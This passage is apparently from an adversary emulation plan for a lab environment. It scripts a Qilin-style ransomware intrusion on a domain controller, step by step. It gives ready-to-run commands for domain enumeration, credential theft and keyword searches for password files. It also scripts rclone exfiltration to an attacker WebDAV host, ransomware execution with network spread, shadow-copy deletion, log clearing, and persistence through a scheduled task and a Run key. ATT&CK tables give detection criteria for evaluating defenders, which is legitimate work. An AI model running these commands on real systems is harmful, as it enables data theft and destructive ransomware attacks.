    CERATO
    DIMETRODON
    PTERODACTYL
    MEGALO
    VCENTER
    IGUANADON
    HIPPODRACO
    ```

- 🕑 Record the timestamp

- ☣️ In the same PowerShell prompt, run the following command to enumerate domain
users (use the Guacamole sidebar menu to copy-paste).

  ```psh
  net user /domain
  ```

  - ***Expected Output***

    ```text
    User accounts for \\TRICERATOPS
    
    -------------------------------------------------------------------------------
    $541000-AFIIGGIOTP8S     Administrator            agrant
    authentik                devadmin                 dnedry
    esattler                 evals_domain_admin       evals_domain_user
    Guest                    HealthMailbox0b6f046     HealthMailbox5a6b9d4
    HealthMailbox5fd0ac1     HealthMailbox6662b8b     HealthMailbox6b519b9
    HealthMailbox9258bda     HealthMailboxa21d282     HealthMailboxa7ea013
    HealthMailboxc5b1618     HealthMailboxd400e09     HealthMailboxfa6aed2
    hwu                      imalcolm                 jhammond
    krbtgt                   lmurphy                  preflights_user
    rarnold                  rmuldoon                 SM_1a865bbf9c1d4ba18
    SM_1ddafbcbda91412f9     SM_2b3637caec3a4c98b     SM_8aac0e2708d2441b9
    SM_a5727dac59f44cb79     SM_a6713e35bf5141c0a     SM_b145dd871cf34ade8
    SM_bb921b912f0f460ab     SM_d09b7625335045578     tmurphy
    vcenter                  vendor_domain_admin      vendor_domain_user
    The command completed successfully.
    ```

- 🕑 Record the timestamp

- ☣️ In the same PowerShell prompt, run the following command to enumerate domain
admins (use the Guacamole sidebar menu to copy-paste).

  ```psh
  net group "domain admins" /domain
  ```

  - ***Expected Output***

    ```text
    Group name     Domain Admins
    Comment        Domain Admins
    
    Members
    
    -------------------------------------------------------------------------------
    Administrator            esattler                 evals_domain_admin
    imalcolm                 jhammond                 preflights_user
    vendor_domain_admin
    The command completed successfully.
    ```

- 🕑 Record the timestamp

- ☣️ In the same PowerShell prompt, run the following command to enumerate domain
trust information (use the Guacamole sidebar menu to copy-paste).

  ```psh
  nltest /domain_trusts
  ```

  - ***Expected Output***

    ```text
    List of domain trusts:
        0: ISLANUBLAR islanublar.net (NT 5) (Forest Tree Root) (Primary Domain) (Native)
    The command completed successfully
    ```

- 🕑 Record the timestamp

### Reference Tables

| Tactic | Technique ID | Technique Name | Platform | Detection Criteria | Category | Red Team Activity | Hosts | Users | Source Code Links | Relevant CTI Reports
|  - | - | - | - | - | - | - | - | - | - | -
| Initial Access | T1133 | External Remote Services | Windows | Adversary authenticates to victim SSO as `esattler` | Medium | Adversary logs into victim SSO as `esattler` | giantsloth (10.22.2.101) | esattler | - | -
| Initial Access | T1021.001 | Remote Services: Remote Desktop Protocol | Windows | Adversary RDPs into triceratops (10.22.3.100) as `esattler` | Medium | Adversary RDPs into domain controller as `esattler` through Guacamole | triceratops (10.22.3.100), iguanadon (10.22.2.103) | esattler | - | [5], [7], [19], [23]
| Initial Access | T1078.002 | Valid Accounts: Domain Accounts | Windows | Adversary RDPs into triceratops (10.22.3.100) using legitimate credentials for `esattler` | Medium | Adversary RDPs into domain controller using legitimate credentials for `esattler` | triceratops (10.22.3.100) | esattler | - | [5], [7], [19], [23]
| Execution | T1059.001 | Command and Scripting Interpreter: PowerShell | Windows | `esattler` executes `powershell.exe` | High | Adversary runs PowerShell as `esattler` | triceratops (10.22.3.100) | esattler | - | [5], [19], [23]
| Discovery | T1018 | Remote System Discovery | Windows | PowerShell runs the `Get-ADComputer` cmdlet. | Low | Adversary runs the `Get-ADComputer` PowerShell cmdlet to find domain hosts | triceratops (10.22.3.100) | esattler | - | [5]
| Discovery | T1087.002 | Account Discovery: Domain Account | Windows | `powershell.exe` executes `net user /domain`. | Low | Adversary runs `net user /domain` in PowerShell to find domain users | triceratops (10.22.3.100) | esattler | - | [5]
| Discovery | T1069.002 | Permission Groups Discovery: Domain Groups | Windows | `powershell.exe` executes `net group "domain admins" /domain`. | Low | Adversary runs `net group "domain admins" /domain` in PowerShell to find domain admins | triceratops (10.22.3.100) | esattler | - | [23]
| Discovery | T1482 | Domain Trust Discovery | Windows | `powershell.exe` executes `nltest /domain_trusts`. | Low | Adversary runs `nltest /domain_trusts` in PowerShell to enumerate domain trusts | triceratops (10.22.3.100) | esattler | - | [23]

## Step 4 - Collection and Exfiltration (RAS)

### Voice Track

The ransomware affiliate transfers a malicious archive `dark.zip` from
attacker-controlled infrastructure to the victim Domain Controller `triceratops`
through the Guacamole session's shared drive upload feature. The archive
contains a malicious batch script, rclone, network scanner tool, and credential
access tools. The ransomware affiliate unzips the archive into
`C:\Users\esattler\dark` and then executes the extracted batch script
`!dark.bat`, which executes the credential access tools on the domain
controller.
The affiliate then performs a ping sweep on the local network using
the network scanner tool. Afterwards, the affiliate executes PowerShell commands
to search for sensitive files and uses notepad.exe and mspaint.exe to manually
preview collected sensitive files. The collected files are compressed and
password-protected using WinRar directly on the domain controller, and the
affiliate then exfiltrates the rar archive to attacker-controlled infrastructure
via Rclone.

### Procedures

- ☣️ In the Guacamole session to the domain controller `triceratops
(10.22.3.100)`, open the Guacamole sidebar menu by pressing ctrl+alt+shift
(Windows lifecycle) or ctrl+option+shift (Mac lifecycle). Under `Devices`,
select `Shared Drive`. Select the `Upload Files` button and navigate to
`/opt/kalidev/clickfix_qilin/Resources/payloads/dark.zip` and select the file to
upload it to the domain controller. Press the Guacamole sidebar menu key
combination again to exit the options menu.

- ☣️ Open file explorer, go to `This PC` on the left-hand side, then navigate to
`Guacamole Filesystem on Guacamole RDP`.  Select the `dark.zip` archive,
right-click on it, and select `Extract All`. Change the extract destination
directory to `C:\Users\esattler\dark` and ensure the option is checked to open
the folder after extraction. Click Extract and verify the extracted directory
contains the zip file contents.

- ☣️ Open an administrator command prompt on the Domain Controller by searching
for `Command Prompt` and selecting `Run as administrator.` Execute the following
command to execute the credential access script `!dark.bat` from the extracted
archive (use the Guacamole sidebar menu to copy-paste)

  ```cmd
  C:\Users\esattler\dark\!dark.bat
  ```

  - ***Expected Output***

    ```text
    The operation completed successfully.
    The operation completed successfully.
    ```

- 📸 Screenshot the following items:
  - 📺 The RDP window

- ☣️ In file explorer, go to `C:\Users\esattler\dark\!logging\hashes`. Right-click
on `n.txt` and open it using notepad. If the file is empty, that is okay. Keep
the notepad window open.

- ☣️ Right-click on `w.txt` and open it using notepad. Ensure the file is not
empty and that browser credentials were obtained. Take a screenshot of both
notepad windows and then close them.

- 📸 Screenshot the following items:
  - 📺 The RDP window

- ☣️ In file explorer, navigate to `C:\Users\esattler\dark` and double-click
`NstBasic.exe` to execute it.

- ☣️ In the left-hand menu, select `Scanning Tools` -> `Ping Scanner`.

- ☣️ In the `Start IPv4` box, enter `10.22.4.1` (use the Guacamole sidebar menu to
copy-paste). In the `End IPv4` box, enter `10.22.4.254` (use the Guacamole
sidebar menu to copy-paste)

- ☣️ Ensure the `Find Hostnames for IP Addresses`, `Skip .0/.255 IPs`, and `Enable
Post-Scan Delete of Non-Responding IPs` boxes are all checked, then click the
"Start Scan" button.

- ☣️ Wait for the scan to finish, then right click in the results window and
select `Save Results to Text File`.

- ☣️ In the save window, navigate to `C:\Users\esattler\dark\!logging\hashes`, and
set the destination file name as `p.txt` and save-as type as `All Files`. Select
`Save` and exit out of the `NstBasic.exe` window

- ☣️ In the elevated PowerShell prompt on the domain controller, run the following
command to search for files of interest (use the Guacamole sidebar menu to
copy-paste).

  ```psh
  $keywords = @("username", "password", "passwd", "credential", "secret");
  $exts = @("*.pdf", "*.docx", "*.xlsx", "*.txt", "*.md");
  $exts2 = @("*.jpg", "*.png", "*.jpeg");
  gci -Path "C:\Users" -Recurse -File -Include $exts | ?{ Select-String -Path "$_" -Pattern $keywords } | %{ cp "$($_.fullname)" "C:\Users\esattler\dark\!logging" -force; $_.FullName}
  gci -Path "C:\Users" -Recurse -File -Include $exts2 | ?{ $_.Name -match "secret|network|diagram" } | %{ cp "$($_.fullname)" "C:\Users\esattler\dark\!logging" -force; $_.FullName }
  ```

  - ***Expected Output***

    ```text
    C:\Users\esattler\dark\!logging\hashes\w.txt
    C:\Users\evals_domain_admin\Downloads\Disk2vhd\Eula.txt
    C:\Users\Public\Documents\DomainReview\domain-admin-notes.txt
    C:\Users\Public\Documents\DomainReview\rotation-reminder.md
    C:\Users\Public\vpn-credential-review.pdf
    C:\Users\Public\branch-diagram.jpeg
    C:\Users\Public\network-diagram.png
    C:\Users\Public\secret-topology.jpg
    ```

- ☣️ In file explorer, go to `C:\Users\esattler\dark\!logging`. Right-click on
`domain-admin-notes.txt` and open it in notepad. Do the same for `Eula.txt`.
Close the notepad windows when finished.

- ☣️ Right-click on `secret-topology` and open it in Paint. Do the same for
`network-diagram`. Close Paint windows when finished.

- ☣️ From the elevated PowerShell prompt in the victim domain controller, run the
following command to compress the staging directory (use the Guacamole sidebar
menu to copy-paste).

  ```psh
  rar a -hpCl3v3rG1rl C:\Users\esattler\archive.rar C:\Users\esattler\dark\!logging
  ```

  - ***Expected Output***

    ```text
    RAR 7.21 x64   Copyright (c) 1993-2026 Alexander Roshal   27 Apr 2026
    Trial version             Type 'rar -?' for help
    
    Evaluation copy. Please register.
    
    Creating archive C:\Users\esattler\archive.rar
    
    Adding    C:\Users\esattler\dark\!logging\branch-diagram.jpeg         OK
    Adding    C:\Users\esattler\dark\!logging\domain-admin-notes.txt      OK
    Adding    C:\Users\esattler\dark\!logging\Eula.txt                    OK
    Adding    C:\Users\esattler\dark\!logging\hashes\n.txt                OK
    Adding    C:\Users\esattler\dark\!logging\hashes\p.txt                OK
    Adding    C:\Users\esattler\dark\!logging\hashes\w.txt                OK
    Adding    C:\Users\esattler\dark\!logging\network-diagram.png         OK
    Adding    C:\Users\esattler\dark\!logging\rotation-reminder.md        OK
    Adding    C:\Users\esattler\dark\!logging\secret-topology.jpg         OK
    Adding    C:\Users\esattler\dark\!logging\vpn-credential-review.pdf   OK
    Adding    C:\Users\esattler\dark\!logging\w.txt                       OK
    Adding    C:\Users\esattler\dark\!logging\hashes                      OK
    Adding    C:\Users\esattler\dark\!logging                             OK
    Done
    ```

- ☣️ From the elevated PowerShell prompt in the victim domain controller, run the
following commands to exfiltrate the zip archive using Rclone (use the Guacamole
sidebar menu to copy-paste).

  ```psh
  C:\Users\esattler\dark\rclone.exe config create webdav webdav url=https://muldoonclevergirl.net --config C:\Users\esattler\dark\r.conf
  C:\Users\esattler\dark\rclone.exe sync C:\Users\esattler\archive.rar webdav:backup --transfers 8 --no-check-certificate --config C:\Users\esattler\dark\r.conf
  ```

  - ***Expected Output***

    ```text
    2026/07/01 18:56:19 NOTICE: Config file "C:\Users\esattler\dark\r.conf" not found - using defaults
    [webdav]
    type = webdav
    url = https://muldoonclevergirl.net
    ```

- 🕑 Record the timestamp

- ☣️ In Kali, open a new bash terminal tab and run the following commands to
verify the exfiltration succeeded via rclone. Ensure the file size is non-zero

  ```bash
  ls -al /srv/http/backup/archive.rar
  ```

  - ***Expected Output***

    ```text
    -rw-r--r-- 1 root root 11566 Jul 10 16:38 /srv/http/backup/archive.rar
    ```

- 📸 Screenshot the following items:
  - 📕 Adversary output

- ☣️ Switch back to your Guacamole session to the domain controller and close out
of all windows except for the PowerShell prompt. In the elevated PowerShell
prompt, run the following command to clean up artifacts from the step (use the
Guacamole sidebar menu to copy-paste).

  ```psh
  rm -recurse -force C:\Users\esattler\dark;
  rm -force "\\tsclient\Guacamole Filesystem\dark.zip"
  ```

### Reference Tables

| Tactic | Technique ID | Technique Name | Platform | Detection Criteria | Category | Red Team Activity | Hosts | Users | Source Code Links | Relevant CTI Reports
|  - | - | - | - | - | - | - | - | - | - | -
| Command and Control | T1105 | Ingress Tool Transfer | Windows | File `dark.zip` is saved to `\\tsclient\Guacamole Filesystem` | Medium | Ransomware affiliate ingresses the malicious zip archive to `\\tsclient\Guacamole Filesystem\dark.zip` | triceratops (10.22.3.100), iguanadon (10.22.2.103) | esattler | [packager.ps1](../Resources/step4_cred_access/packager.ps1#L112-L135) | [3], [5]
| Execution | T1059.003 | Command and Scripting Interpreter: Windows Command Shell | Windows | `cmd.exe` executes batch script `C:\Users\esattler\dark\!dark.bat` | High | Adversary executes batch script `C:\Users\esattler\dark\!dark.bat` | triceratops (10.22.3.100) | esattler | [dark.bat.template](../Resources/step4_cred_access/dark.bat.template) | [3], [5]
| Defense Evasion | T1027.010 | Obfuscated Files or Information: Command Obfuscation | Windows | Batch script `C:\Users\esattler\dark\!dark.bat` contains obfuscated commands | Medium | Batch script `C:\Users\esattler\dark\!dark.bat` contains obfuscated commands | triceratops (10.22.3.100) | esattler | [dark.bat.template](../Resources/step4_cred_access/dark.bat.template), [packager.ps1](../Resources/step4_cred_access/packager.ps1#L66-L110) | [5]
| Collection | T1074.001 | Data Staged: Local Data Staging | Windows | cmd.exe creates staging directory `C:\Users\esattler\dark\!logging\hashes` | Medium | Batch script creates staging directory `C:\Users\esattler\dark\!logging` | triceratops (10.22.3.100) | esattler | [dark.bat.template](../Resources/step4_cred_access/dark.bat.template#L55-L58) | [3], [5]
| Credential Access | T1555.003 | Credentials from Password Stores: Credentials from Web Browsers | Windows | `WebBrowserPassView.exe` accesses browser credentials | Medium | Adversary accesses browser credentials using `WebBrowserPassView.exe` | triceratops (10.22.3.100) | esattler | [dark.bat.template](../Resources/step4_cred_access/dark.bat.template#L63-L64) | [3], [5]
| Credential Access | T1555 | Credentials from Password Stores | Windows | `netpass.exe` accesses credentials stored on the host | Medium | Adversary accesses credentials using `netpass.exe` | triceratops (10.22.3.100) | esattler | [dark.bat.template](../Resources/step4_cred_access/dark.bat.template#L60-L61) | [3], [5]
| Discovery | T1018 | Remote System Discovery | Windows | `NstBasic.exe` pings hosts across the network. | Low | Adversary performs a ping sweep of the local network using `NstBasic.exe` | triceratops (10.22.3.100) | esattler | - | [5], [19], [21], [23]
| Collection | T1005 | Data from Local System | Windows | PowerShell searches for files in `C:\Users` | Medium | Adversary searches for files of interest in `C:\Users` | triceratops (10.22.3.100) | esattler | - | [5]
| Credential Access | T1552.001 | Unsecured Credentials: Credentials In Files | Windows | PowerShell searches for files containing terms such as `username`, `password`, `credential`, and `secret` | Medium | Adversary searches for files containing terms such as `username`, `password`, and `credential` | triceratops (10.22.3.100) | esattler | - | [5]
| Collection | T1560.001 | Archive Collected Data: Archive via Utility | Windows | `rar.exe` compresses `C:\Users\esattler\dark\!logging` into `C:\Users\esattler\archive.rar` | Medium | Ransomware affiliate executes `rar.exe` to compress `C:\Users\esattler\dark\!logging` into password-protected archive `C:\Users\esattler\archive.rar` | triceratops (10.22.3.100) | esattler | - | [5]
| Exfiltration | T1048.002 | Exfiltration Over Alternative Protocol: Exfiltration Over Asymmetric Encrypted Non-C2 Protocol | Windows | `C:\Users\esattler\dark\rclone.exe` exfiltrates `archive.rar` to `https://muldoonclevergirl.net` over HTTPS | Critical | Ransomware affiliate executes `C:\Users\esattler\dark\rclone.exe` to exfiltrate `archive.rar` to `https://muldoonclevergirl.net` over HTTPS | triceratops (10.22.3.100) | esattler | - | [27]
| Defense Evasion | T1070.004 | Indicator Removal: File Deletion | Windows | `powershell.exe` deletes `C:\Users\esattler\dark` and `"\\tsclient\Guacamole Filesystem\dark.zip"` | Medium | Adversary deletes `C:\Users\esattler\dark` and `"\\tsclient\Guacamole Filesystem\dark.zip"` | triceratops (10.22.3.100) | esattler | - | [19]

## Step 5 - Impact (RAS)

### Voice Track

The affiliate ingresses Qilin ransomware (`baryonyx.exe`) and executes it on the domain
controller.
The ransomware will enumerate domain hosts, delete all volume shadow
copies, continuously clear Windows event logs, propagate to domain hosts using
PsExec, stop services and processes that could interfere with encryption, and
traverses through the file system to encrypt files using AES-256-CTR. The
ransomware will drop a ransom note in affected directories and will also change
the wallpaper to a ransomware image.

### Procedures

- ☣️ In the Guacamole session to the domain controller `triceratops
(10.22.3.100)`, open the Guacamole sidebar menu by pressing ctrl+alt+shift
(Windows lifecycle) or ctrl+option+shift (Mac lifecycle). Under `Devices`,
select `Shared Drive`. Select the `Upload Files` button and navigate to
`/opt/kalidev/clickfix_qilin/Resources/payloads/baryonyx.exe` and select the file to
upload it to the domain controller. Press the Guacamole sidebar menu key
combination again to exit the options menu.

- ☣️ From the elevated PowerShell prompt in the victim domain controller, run the
following command to move the ransomware to the user's home directory and
execute it (use the Guacamole sidebar menu to copy-paste). Wait several minutes
for the ransomware to output the ASCII art and finish execution. (Note: we move
the ransomware prior to execution, because executing it directly from the
Guacamole Filesystem drive is too slow)

  ```psh
  mv "\\tsclient\Guacamole Filesystem\baryonyx.exe" C:\Users\esattler\baryonyx.exe;
  C:\Users\esattler\baryonyx.exe  --pw "PLEASEEEEE!!!!!!" --spread true
  ```

  - ***Expected Output***

    ```text
     _     _  __        __ _           _
    | |   (_)/ _|      / _(_)         | |
    | |    _| |_ ___  | |_ _ _ __   __| |___    __ _  __      ____ _ _   _
    | |   | |  _/ _ \ |  _| | '_ \ / _` / __|  / _` | \ \ /\ / / _` | | | |
    | |___| | ||  __/ | | | | | | | (_| \__ \ | (_| |  \ V  V / (_| | |_| |
    \_____/_|_| \___| |_| |_|_| |_|\__,_|___/  \__,_|   \_/\_/ \__,_|\__, |
                                                                      __/ |
                                                                     |___/
    ```

- 🕑 Record the timestamp

- ☣️ On the domain controller, open file explorer and verify that files have been
encrypted and renamed and that the ransom note was dropped affected directories
(e.g. in `C:\Users\Public`). Note that the wallpaper change will not be visible
during your current RDP/Guacamole session. (Note - at the end of the scenario,
we will upload Qilin logs from all affected hosts to verify activity was
correctly performed)

- ☣️ Switch to your RDP session to the jumpbox and go to your RDP session to
`dimetrodon (10.22.4.101)` from inside the jumpbox. Open file explorer and
verify that files have been encrypted and renamed and that the ransom note was
dropped affected directories (e.g. in `C:\Users\Public`). Also verify that the
shared drive `Z:\` also had its files encrypted in File Explorer. Note that the
wallpaper change will not be visible during your current RDP/Guacamole session.

### Reference Tables

| Tactic | Technique ID | Technique Name | Platform | Detection Criteria | Category | Red Team Activity | Hosts | Users | Source Code Links | Relevant CTI Reports
|  - | - | - | - | - | - | - | - | - | - | -
| Command and Control | T1105 | Ingress Tool Transfer | Windows | `baryonyx.exe` (Qilin ransomware) is saved to `\\tsclient\Guacamole Filesystem\baryonyx.exe` | Medium | Ransomware affiliate copies the ransomware `baryonyx.exe` to `\\tsclient\Guacamole Filesystem\baryonyx.exe` | triceratops (10.22.3.100), iguanadon (10.22.2.103) | esattler | - | -
| Defense Evasion | T1480.002 | Execution Guardrails: Mutual Exclusion | Windows | `C:\Users\esattler\baryonyx.exe` creates global mutex `Global\21eebd18-cffd-4fd5-ac27-962322291d31` to ensure only one instance runs at a time on the host. | Medium | Ransomware creates a mutex to ensure only one instance runs at a time on the host. | triceratops (10.22.3.100) | esattler | [mutex_check](../Resources/qilin/src/evasion.rs#L13-L57) | [1], [11]
| Execution | T1059.001 | Command and Scripting Interpreter: PowerShell | Windows | Qilin ransomware `C:\Users\esattler\baryonyx.exe` executes PowerShell. | High | Ransomware executes PowerShell commands. | triceratops (10.22.3.100) | esattler | [clear_logs](../Resources/qilin/src/evasion.rs#L59-L81) | [1], [5], [11], [15]
| Defense Evasion | T1070.001 | Indicator Removal: Clear Windows Event Logs | Windows | `C:\Users\esattler\baryonyx.exe` runs the `Get-WinEvent` and `[System.Diagnostics.Eventing.Reader.EventLogSession]::GlobalSession.ClearLog` PowerShell commands to delete Windows Event logs periodically. | Medium | Ransomware runs the `Get-WinEvent` and `[System.Diagnostics.Eventing.Reader.EventLogSession]::GlobalSession.ClearLog` PowerShell commands to delete Windows Event logs periodically. | triceratops (10.22.3.100) | esattler | [clear_logs](../Resources/qilin/src/evasion.rs#L59-L81) | [1], [5], [11], [15]
| Discovery | T1018 | Remote System Discovery | Windows | `C:\Users\esattler\baryonyx.exe` runs the `Get-ADComputer` PowerShell cmdlet. | Low | `baryonyx.exe` runs the `Get-ADComputer` PowerShell cmdlet to find domain hosts | triceratops (10.22.3.100) | esattler | [adsweep](../Resources/qilin/src/discovery.rs#L8-L72) | [5], [15]
| Defense Evasion | T1112 | Modify Registry | Windows | `C:\Users\esattler\baryonyx.exe` modifies the registry value at `HKLM\SYSTEM\CurrentControlSet\Services\LanmanServer\Parameters\MaxMpxCt`. | Medium | Ransomware modifies the registry value at `HKLM\SYSTEM\CurrentControlSet\Services\LanmanServer\Parameters\MaxMpxCt` to increase the number of outstanding network requests per client. | triceratops (10.22.3.100) | esattler | [set_registry_key_dword](../Resources/qilin/src/main.rs#L165) | [15]
| Defense Evasion | T1027.009 | Obfuscated Files or Information: Embedded Payloads | Windows | `C:\Users\esattler\baryonyx.exe` contains an embedded PsExec payload. | Medium | `baryonyx.exe` contains an embedded PsExec payload. | triceratops (10.22.3.100) | esattler | [encrypt_asset](../Resources/qilin/src/propagation.rs#L8) | [1], [5], [15]
| Lateral Movement | T1570 | Lateral Tool Transfer | Windows | `C:\Users\esattler\baryonyx.exe` copies itself to other hosts via PsExec. | Critical | `baryonyx.exe` copies itself to other hosts via PsExec. | triceratops (10.22.3.100), dimetrodon (10.22.4.101), pterodactyl (10.22.4.102), megalo (10.22.4.103), cerato (10.22.4.104), stego (10.22.3.101), mammoth (10.22.2.100) | esattler | [remote_prop](../Resources/qilin/src/propagation.rs#L61-L109) | [1], [5], [15]
| Lateral Movement | T1021.002 | Remote Services: SMB/Windows Admin Shares | Windows | PsExec connects to `ADMIN$` shares on remote hosts. | Critical | PsExec connects to `ADMIN$` shares on remote hosts. | triceratops (10.22.3.100), dimetrodon (10.22.4.101), pterodactyl (10.22.4.102), megalo (10.22.4.103), cerato (10.22.4.104), stego (10.22.3.101), mammoth (10.22.2.100) | esattler | - | [1], [5], [15]
| Privilege Escalation | T1543.003 | Create or Modify System Process: Windows Service | Windows | PsExec creates a service to execute as SYSTEM. | High | PsExec creates a service to execute as SYSTEM | triceratops (10.22.3.100), dimetrodon (10.22.4.101), pterodactyl (10.22.4.102), megalo (10.22.4.103), cerato (10.22.4.104), stego (10.22.3.101), mammoth (10.22.2.100) | esattler | - | [1], [5], [15]
| Execution | T1569.002 | System Services: Service Execution | Windows | PsExec executes `baryonyx.exe` on other hosts in the domain. | High | `baryonyx.exe` is executed on other hosts via PsExec. | triceratops (10.22.3.100), dimetrodon (10.22.4.101), pterodactyl (10.22.4.102), megalo (10.22.4.103), cerato (10.22.4.104), stego (10.22.3.101), mammoth (10.22.2.100) | esattler | [remote_prop](../Resources/qilin/src/propagation.rs#L61-L109) | [1], [5], [15]
| Impact | T1490 | Inhibit System Recovery | Windows | `C:\Users\esattler\baryonyx.exe` executes `vssadmin.exe Delete Shadows /all /quiet`. | Critical | `baryonyx.exe` runs `vssadmin.exe Delete Shadows /all /quiet` to delete shadow copies | triceratops (10.22.3.100) | esattler | [disable_vss](../Resources/qilin/src/impact.rs#L183-L189) | [1], [5], [11], [15]
| Impact | T1489 | Service Stop | Windows | `C:\Users\esattler\baryonyx.exe` executes `net.exe stop vss`. | Critical | `baryonyx.exe` stops the VSS service by running `net.exe stop vss` | triceratops (10.22.3.100) | esattler | [disable_vss](../Resources/qilin/src/impact.rs#L191-L197) | [1], [5], [11], [15]
| Impact | T1489 | Service Stop | Windows | `C:\Users\esattler\baryonyx.exe` stops various processes in preparation for encryption. | Critical | `baryonyx.exe` stops various processes in preparation for encryption | triceratops (10.22.3.100) | esattler | [terminate_services](../Resources/qilin/src/impact.rs#L208-L249) | [1], [5], [11], [15]
| Defense Evasion | T1222 | File and Directory Permissions Modification | Windows | `C:\Users\esattler\baryonyx.exe` executes `fsutil behavior set SymlinkEvaluation R2R:1` and `fsutil behavior set SymlinkEvaluation R2L:1` | Medium | Ransomware executes `fsutil behavior set SymlinkEvaluation R2R:1` and `fsutil behavior set SymlinkEvaluation R2L:1` to set symbolic link behavior. | triceratops (10.22.3.100) | esattler | [fsutil](../Resources/qilin/src/main.rs#L193-L205) | [5], [15]
| Discovery | T1083 | File and Directory Discovery | Windows | `C:\Users\esattler\baryonyx.exe` iterates over the file system to look for files to encrypt | Low | Ransomware iterates over the file system to look for files to encrypt | triceratops (10.22.3.100) | esattler | [enumerate_and_encrypt](../Resources/qilin/src/impact.rs#L457-L476) | [1], [5], [11], [15]
| Discovery | T1135 | Network Share Discovery | Windows | `C:\Users\esattler\baryonyx.exe` discovers and iterates over mounted network shares to look for files to encrypt | Low | Ransomware iterates over mounted network shares to look for files to encrypt | triceratops (10.22.3.100) | esattler | [discover disks and drives](../Resources/qilin/src/main.rs#L216-L236) | [5], [11], [15]
| Impact | T1486 | Data Encrypted for Impact | Windows | `C:\Users\esattler\baryonyx.exe` encrypts files using AES-256-CTR and adds a custom extension | Critical | `baryonyx.exe` encrypts files using AES-256-CTR and adds a custom extension | triceratops (10.22.3.100), dimetrodon (10.22.4.101), pterodactyl (10.22.4.102), megalo (10.22.4.103), cerato (10.22.4.104), stego (10.22.3.101), mammoth (10.22.2.100) | esattler | [encrypt](../Resources/qilin/src/encrypt.rs#L87-L116) | [1], [11], [15]
| Impact | T1491.001 | Defacement: Internal Defacement | Windows | `C:\Users\esattler\baryonyx.exe` writes ransom note files in affected directories. | Critical | `baryonyx.exe` drops ransom note files in affected directories. | triceratops (10.22.3.100), dimetrodon (10.22.4.101), pterodactyl (10.22.4.102), megalo (10.22.4.103), cerato (10.22.4.104), stego (10.22.3.101), mammoth (10.22.2.100) | esattler | [drop ransom note](../Resources/qilin/src/impact.rs#L700-L731) | [1], [5], [11]
| Impact | T1491.001 | Defacement: Internal Defacement | Windows | `C:\Users\esattler\baryonyx.exe` changes the wallpaper on affected hosts. | Critical | `baryonyx.exe` changes the wallpaper on affected hosts. | triceratops (10.22.3.100), dimetrodon (10.22.4.101), pterodactyl (10.22.4.102), megalo (10.22.4.103), cerato (10.22.4.104), stego (10.22.3.101), mammoth (10.22.2.100) | esattler | [deface](../Resources/qilin/src/impact.rs#L39-L73) | [1], [5], [15]
| Impact | T1561.001 | Disk Wipe: Disk Content Wipe | Windows | `C:\Users\esattler\baryonyx.exe` executes `cipher.exe /w:C:` to overwrite free disk space. | Critical | `baryonyx.exe` executes `cipher.exe /w:C:` to overwrite free disk space | triceratops (10.22.3.100), dimetrodon (10.22.4.101), pterodactyl (10.22.4.102), megalo (10.22.4.103), cerato (10.22.4.104), stego (10.22.3.101), mammoth (10.22.2.100) | esattler | [disk_wipe](../Resources/qilin/src/impact.rs#L75-L100) | [15]

## Step 6 - Post-Ransomware Persistence

### Voice Track

After executing the ransomware, the affiliate achieves persistence by setting
scheduled tasks and performing registry modifications. The affiliate creates a
new scheduled task `TVRestoration` to execute the ransomware on user logon and
also creates registry modifications to the Registry Run key to execute the
ransomware on any user logon.

### Procedures

- ☣️ From the elevated PowerShell prompt in the victim Domain Controller, run the
following commands to copy the ransomware binary to the `C:\Installer` directory
and masquerade it as a legitimate tool (use the Guacamole sidebar menu to
copy-paste).

  ```psh
  mkdir C:\Installer;
  cp C:\Users\esattler\baryonyx.exe C:\Installer\TeamViewer_Installer_Helper_ba.exe
  ```

  - ***Expected Output***

    ```text
        Directory: C:\
    
    Mode                 LastWriteTime         Length Name
    ----                 -------------         ------ ----
    d-----         6/25/2026   9:13 PM                Installer
    ```

- ☣️ From the elevated PowerShell prompt in the victim Domain Controller, run the
following command to create the sceduled task `TVRestoration` to run the
ransomware binary on user logon (use the Guacamole sidebar menu to copy-paste).

  ```psh
  schtasks /Create /TN TVRestoration /TR "C:\Installer\TeamViewer_Installer_Helper_ba.exe --pw PLEASEEEEE!!!!!!" /RU SYSTEM /SC ONLOGON /F
  ```

  - ***Expected Output***

    ```text
    SUCCESS: The scheduled task "TVRestoration" has successfully been created.
    ```

- 🕑 Record the timestamp

- ☣️ From the elevated PowerShell prompt in the victim Domain Controller, run the
following command to move the ransomware binary to the Administrator's desktop
folder and add it to the Registry Run key for the local machine (use the
Guacamole sidebar menu to copy-paste).

  ```psh
  mv C:\Users\esattler\baryonyx.exe C:\Users\Administrator\Desktop\ba.exe;
  reg add HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run /v kjasd /d "C:\Users\Administrator\Desktop\ba.exe --pw PLEASEEEEE!!!!!!"
  ```

  - ***Expected Output***

    ```text
    The operation completed successfully.
    ```

- 🕑 Record the timestamp

### Reference Tables

| Tactic | Technique ID | Technique Name | Platform | Detection Criteria | Category | Red Team Activity | Hosts | Users | Source Code Links | Relevant CTI Reports
|  - | - | - | - | - | - | - | - | - | - | -
| Defense Evasion | T1036.005 | Masquerading: Match Legitimate Resource Name or Location | Windows | `powershell.exe` copies and renames the ransomware `baryonyx.exe` to `C:\Installer\TeamViewer_Installer_Helper_ba.exe` | Medium | Ransomware affiliate copies the ransomware binary to `C:\Installer\TeamViewer_Installer_Helper_ba.exe` | triceratops (10.22.3.100) | esattler | - | [5]
| Persistence | T1053.005 | Scheduled Task/Job: Scheduled Task | Windows | `powershell.exe` uses `schtasks.exe` to create a scheduled task `TVRestoration` that will execute `C:\Installer\TeamViewer_Installer_Helper_ba.exe` as SYSTEM on user logon | High | Ransomware affiliate creates the scheduled task `TVRestoration` to execute `C:\Installer\TeamViewer_Installer_Helper_ba.exe` as SYSTEM on user logon | triceratops (10.22.3.100) | esattler | - | [5]
| Persistence | T1547.001 | Boot or Logon Autostart Execution: Registry Run Keys / Startup Folder | Windows | `powershell.exe` spawns `reg.exe` to create the `kjasd` registry value under the `HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run` Registry Run key to execute `C:\Users\Administrator\Desktop\ba.exe` | High | Ransomware affiliate adds `C:\Users\Administrator\Desktop\ba.exe` to the Registry Run key `HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run` under value `kjasd` to execute the ransomware on user logon. | triceratops (10.22.3.100) | esattler | - | [5]

## Post-Scenario Ransomware Check

### Voice Track

This step is performed at the end of the scenario, prior to cleanup, to make
sure that all required ransomware components were executed successfully.

